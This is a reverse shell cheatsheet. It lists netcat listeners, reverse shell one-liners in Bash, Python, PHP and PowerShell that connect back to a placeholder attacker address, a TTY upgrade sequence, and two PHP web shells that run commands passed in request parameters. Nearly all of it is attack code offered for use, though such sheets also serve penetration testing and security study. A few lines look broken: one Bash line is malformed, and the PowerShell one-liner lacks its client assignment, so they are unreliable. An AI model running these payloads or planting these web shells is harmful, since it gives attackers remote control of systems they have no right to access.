# 🐚 Reverse Shell Cheatsheet

## Listeners
```bash
nc -lvnp 4444                              # Netcat listener
rlwrap nc -lvnp 4444                       # With readline (better shell)
python3 -m http.server 8080               # HTTP server for file transfer
```

## Bash
```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
exec /bin/bash 0&0 2>&0
```

## Python
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

## PHP
```bash
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

## PowerShell (Windows)
```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length))-ne 0){$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+"PS "+(pwd).Path+">";$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

## Shell Upgrade (TTY)
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Then: Ctrl+Z → stty raw -echo; fg → reset
export TERM=xterm
stty rows 38 columns 116
```

## Web Shells
```php
<?php system($_GET['cmd']); ?>           # PHP webshell
<?php passthru($_REQUEST['cmd']); ?>     # Alternative
```
